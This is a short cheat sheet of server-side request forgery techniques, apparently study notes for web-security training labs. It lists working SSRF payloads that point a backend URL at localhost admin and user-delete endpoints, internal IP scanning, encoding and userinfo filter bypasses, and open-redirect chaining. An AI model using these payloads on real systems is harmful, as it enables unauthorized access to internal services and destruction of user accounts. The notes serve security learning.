# Server-side request forgery (SSRF)
### Requisites
- Backend URL
- Basically fool the server to execute requests other that the indicated in the Backend URL
- It involves:
    - Accessing `/admin` panel
    - Finding the Backend URL

### Diagnosis
- Proxy to check if `GET`, `POST` calls contain two urls, for example:
    - `POST /product/stock` and
    - `stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1`
    - If so modify the backend URL to perform other calls like:
        - `https://localhost/admin`
        - `https://localhost/admin/delete?username=carlos`
- If the backend URL does not work or looks like:
    - `http://192.168.0.1:8080/product/stock/check/productId?storeId=2`
    - Use **Burp Intruder** to scan `192.168.0.X` range 

- If it has defenses anti-`SSRF` for backend URL and it doesn't return results or an error message indicating blocked reasons, try:
    - `http://127.0.0.1/admin`
    - `http://127.1/admin`
    - Double Obfuscate `admin` with `%2561`
        - `http://127.1/%25%36%31%25%36%34%25%36%64%25%36%39%25%36%65/delete?username=carlos`

- If still defenses, try adding a username to the backend URL, like:
    - `http://username@stock.weliketoshop.net:8080/admin`
    - `http://username#@stock.weliketoshop.net:8080/admin` if it's blocked, then double encode `#`
    - `http://localhost:80%25%32%33@stock.weliketoshop.net:8080/admin/delete?username=carlos`

- If backend URL is of the form `/product/etc... `
    - You need to find a URL by navigating the page that uses redirect.
    try:
    - `/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos`